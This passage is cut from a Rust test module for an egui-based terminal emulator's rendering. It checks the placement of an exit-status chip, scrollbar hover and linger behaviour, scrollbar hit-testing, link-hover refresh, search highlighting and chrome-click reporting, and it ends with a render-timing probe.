            label.pos.x
        );
    }

    /// r3-10: on a COVERED command row the chip follows the painted
    /// `❯ cwd cmd` text, not the raw `PS …>` row under the cover.
    #[test]
    fn exit_chip_follows_a_history_cover() {
        let mut b = failed_block_backend();
        b.block_feed.as_mut().unwrap().covers.push(crate::gui::term_backend::PresCover {
            line: 0,
            col: 8,
            cwd: Some("C:\\a-much-longer-working-folder".into()),
            cmd: Some(".\\fail.ps1".into()),
            sig: None,
        });
        let mut rig = Rig::new();
        rig.recs = vec![failed_rec(10, 101)];
        let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        let label = chip_label(&shapes);
        let cmd = glyphs_of(&shapes, ".\\fail.ps1");
        assert_eq!(cmd.len(), 1, "the cover painted its command");
        let cmd_end = cmd[0].pos.x + cmd[0].galley.size().x;
        let want = cmd_end + 2.0 * CELL_W + 6.0;
        assert!(
            (label.pos.x - want).abs() <= 1.0,
            "chip after the cover's command: label at x={} (want ≈{want})",
            label.pos.x
        );
    }

    /// The thumb shapes painted in the scrollbar lane (right of the grid).
    fn thumbs(shapes: &[Shape], b: &TermBackend) -> usize {
        let grid_right = PAD_L + b.size.cols as f32 * CELL_W;
        shapes
            .iter()
            .filter(|s| match s {
                Shape::Rect(r) => {
                    r.rect.min.x >= grid_right - 0.5
                        && r.fill.r() == r.fill.g()
                        && r.fill.g() == r.fill.b()
                        && r.fill.a() > 0
                }
                _ => false,
            })
            .count()
    }

    /// r3-10, S5 (hover-only chrome): the scrollbar thumb is INVISIBLE on a
    /// resting terminal (it sat at alpha 36 forever, the one piece of
    /// chrome on screen), and fades in with the pointer over the terminal.
    #[test]
    fn scrollbar_hides_at_rest_and_shows_on_hover() {
        let mut b = backend_with_lines(10, 200);
        let mut rig = Rig::new();
        for i in 0..20 {
            rig.time = Some(i as f64 * 0.05);
            let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
            assert_eq!(thumbs(&shapes, &b), 0, "no thumb at rest (frame {i})");
        }
        let over = egui::Event::PointerMoved(cell_pos(10, 3));
        let mut seen = 0;
        for i in 20..40 {
            rig.time = Some(i as f64 * 0.05);
            let (_, shapes) = rig.frame(&mut b, vec![over.clone()], egui::Modifiers::NONE);
            seen = thumbs(&shapes, &b);
        }
        assert_eq!(seen, 1, "the thumb shows with the pointer over the terminal");
    }

    /// S5: a scroll shows the thumb for a moment with the pointer away, and
    /// it hides again after the linger.
    #[test]
    fn scrollbar_shows_briefly_after_a_scroll() {
        assert!(!scrollbar_shown(false, false, f64::INFINITY), "rest");
        assert!(scrollbar_shown(true, false, f64::INFINITY), "hover");
        assert!(scrollbar_shown(false, true, f64::INFINITY), "drag");
        assert!(scrollbar_shown(false, false, 0.3), "just scrolled");
        assert!(!scrollbar_shown(false, false, SCROLLBAR_LINGER + 0.01), "linger over");
        let mut b = backend_with_lines(10, 200);
        let mut rig = Rig::new();
        rig.time = Some(0.0);
        rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        let mut out = Vec::new();
        b.scroll(5, &mut out);
        let mut shown_at = None;
        for i in 1..12 {
            rig.time = Some(i as f64 * 0.05);
            let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
            if thumbs(&shapes, &b) > 0 {
                shown_at.get_or_insert(i);
            }
        }
        assert!(shown_at.is_some(), "a scroll reveals the thumb");
        let mut last = 1;
        for i in 0..30 {
            rig.time = Some(0.6 + SCROLLBAR_LINGER + i as f64 * 0.05);
            let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
            last = thumbs(&shapes, &b);
        }
        assert_eq!(last, 0, "hidden again after the linger");
    }

    /// BUG (r2-10): the scrollbar's 10pt grid-side slack claimed every
    /// press over the last column or two of text — selecting the end of a
    /// full-width line jumped the view into history. Only the thumb is
    /// grabbable there; the padding lane stays a jump target.
    #[test]
    fn scrollbar_slack_only_grabs_the_thumb() {
        let b = backend_with_lines(10, 200);
        let g = grid();
        let geom = ScrollbarGeom::compute(&b, g).expect("history");
        let thumb = geom.thumb(g, 0, THUMB_W_HOT); // at the bottom (offset 0)
        let slack_x = g.max.x - 5.0; // over the last column of text
        let off_thumb = Pos2::new(slack_x, g.min.y + 20.0);
        assert!(!thumb.y_range().contains(off_thumb.y), "setup: off the thumb");
        assert!(!scrollbar_hit(&b, g, off_thumb), "text in the slack selects");
        assert!(scrollbar_hit(&b, g, Pos2::new(slack_x, thumb.center().y)), "thumb grabs");
        assert!(scrollbar_hit(&b, g, Pos2::new(g.max.x + 2.0, g.min.y + 20.0)), "lane jumps");
        let none = backend_with_lines(10, 0);
        assert!(!scrollbar_hit(&none, g, Pos2::new(g.max.x + 2.0, g.min.y + 20.0)), "no history");
    }

    /// BUG (r2-10): the Ctrl+hover link was cached per (cell, offset) only;
    /// output replacing the URL under a still pointer kept the stale
    /// underline and hand cursor over the new text.
    #[test]
    fn link_hover_re_resolves_when_output_changes_under_the_pointer() {
        let mut b = backend_with_lines(4, 0);
        b.advance(b"\x1b[?1049h\x1b[Hsee https://example.com/x now");
        let ctrl = egui::Modifiers {
            ctrl: true,
            command: true,
            ..Default::default()
        };
        let mut rig = Rig::new();
        let p = cell_pos(8, 0);
        let accent_rects = |shapes: &[Shape]| {
            shapes
                .iter()
                .filter(|s| matches!(s, Shape::Rect(r) if r.fill == ACCENT))
                .count()
        };
        // (The first frame registers the widget; hover needs the second.)
        rig.frame(&mut b, vec![egui::Event::PointerMoved(p)], ctrl);
        let (_, shapes) = rig.frame(&mut b, vec![egui::Event::PointerMoved(p)], ctrl);
        assert!(accent_rects(&shapes) > 0, "setup: the URL is underlined");
        b.advance(b"\x1b[H\x1b[2Kplain text only, no link here");
        let (_, shapes) = rig.frame(&mut b, Vec::new(), ctrl);
        assert_eq!(accent_rects(&shapes), 0, "stale link underline");
    }

    /// BUG (r2-10): search hits in the continuity-fill rows (scrollback
    /// painted above a bottom-pinned screen) were never highlighted.
    #[test]
    fn search_hits_highlight_in_fill_rows() {
        let mut b = backend_with_lines(8, 0);
        b.advance(b"find the needle here\r\nend\r\n\x1b[2J\x1b[H$ ");
        assert!(b.term.grid().history_size() > 0, "setup: rows went to history");
        let mut rig = Rig::new();
        rig.search = Some(RegexSearch::new("needle").expect("regex"));
        let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        let n = glyphs_of(&shapes, "n")
            .into_iter()
            .map(|t| t.pos)
            .collect::<Vec<_>>();
        assert!(!n.is_empty(), "setup: the fill paints the history row");
        let hits = shapes
            .iter()
            .filter(|s| matches!(s, Shape::Rect(r) if r.fill == SEARCH_HL || r.fill == SEARCH_CURRENT))
            .count();
        assert_eq!(hits, "needle".len(), "each matched cell is highlighted");
    }

    /// Cross-section (r2-09, dead-terminal relaunch): a click consumed by
    /// the view's chrome is reported as such on BOTH its press and release
    /// frames; a plain body click is not.
    #[test]
    fn chrome_clicks_are_reported_body_clicks_are_not() {
        let none = egui::Modifiers::NONE;
        let click = |rig: &mut Rig, b: &mut TermBackend, p: Pos2| {
            rig.frame(b, vec![egui::Event::PointerMoved(p)], none);
            let (down, _) = rig.frame(b, vec![press(p, PointerButton::Primary, true)], none);
            let (up, _) = rig.frame(b, vec![press(p, PointerButton::Primary, false)], none);
            (down.chrome_click, up.chrome_click)
        };
        let mut b = backend_with_lines(10, 200);
        let mut rig = Rig::new();
        let g = grid_inner_rect(Rect::from_min_size(Pos2::ZERO, Rig::widget_size(&b)));
        // Scrollbar lane (padding side).
        let lane = Pos2::new(g.max.x + 2.0, g.min.y + 30.0);
        assert_eq!(click(&mut rig, &mut b, lane), (true, true), "scrollbar");
        // Jump-to-bottom pill (only while scrolled back).
        b.scroll(5, &mut Vec::new());
        assert!(b.term.grid().display_offset() > 0, "setup: scrolled back");
        let pill = jump_pill_rect(g).center();
        assert_eq!(click(&mut rig, &mut b, pill), (true, true), "jump pill");
        // A plain body click.
        let body = Pos2::new(g.min.x + 40.0, g.min.y + 40.0);
        assert_eq!(click(&mut rig, &mut b, body), (false, false), "body");
    }

    /// Frame-cost probe (run on demand: `cargo test --release -- --ignored
    /// render_cost`): a full 200×60 screen of streaming text, rendered
    /// through the real `show` on one long-lived context, as a Working
    /// terminal repaints it. Prints the mean per-frame cost.
    #[test]
    #[ignore = "timing probe, not a correctness test"]
    fn render_cost_full_grid() {
        let mut b = TermBackend::new(GridSize {
            cols: 200,
            rows: 60,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        let ctx = egui::Context::default();
        let mut glyphs = GlyphCache::default();
        let mut scratch = RenderScratch::default();
        let bindings = BindingsLayout::default();
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let font = FontId::monospace(14.0);
        let size = Vec2::new(200.0 * CELL_W + PAD_L + PAD_R, 60.0 * CELL_H + PAD_T + PAD_B);
        let line: String = (0..199).map(|i| (b'!' + (i % 90) as u8) as char).collect();
        let mut frame = |b: &mut TermBackend| {
            let raw = egui::RawInput {
                screen_rect: Some(Rect::from_min_size(Pos2::ZERO, size)),
                ..Default::default()
            };
            ctx.run_ui(raw, |ui| {
                glyphs.sync(font.clone(), 1.0);
                show(
                    ui,
                    b,
                    &bindings,
                    font.clone(),
                    true,
                    &mut re,
                    &mut glyphs,
                    &mut scratch,
                    1.0,
                    None,
                    None,
                    None,
                    None,
                    ViewOpts::default(),
                );
            })
        };
        for _ in 0..60 {
            b.advance(format!("\x1b[1m{line}\x1b[0m\r\n").as_bytes());
        }
        for _ in 0..5 {
            frame(&mut b); // warm the caches
        }
        let n = 100;
        let t0 = std::time::Instant::now();
        for i in 0..n {
            b.advance(format!("{i} {line}\r\n").as_bytes());
            frame(&mut b);
        }
        let per = t0.elapsed().as_secs_f64() * 1000.0 / n as f64;
        eprintln!("render_cost_full_grid: {per:.3} ms/frame (200x60)");
    }
}
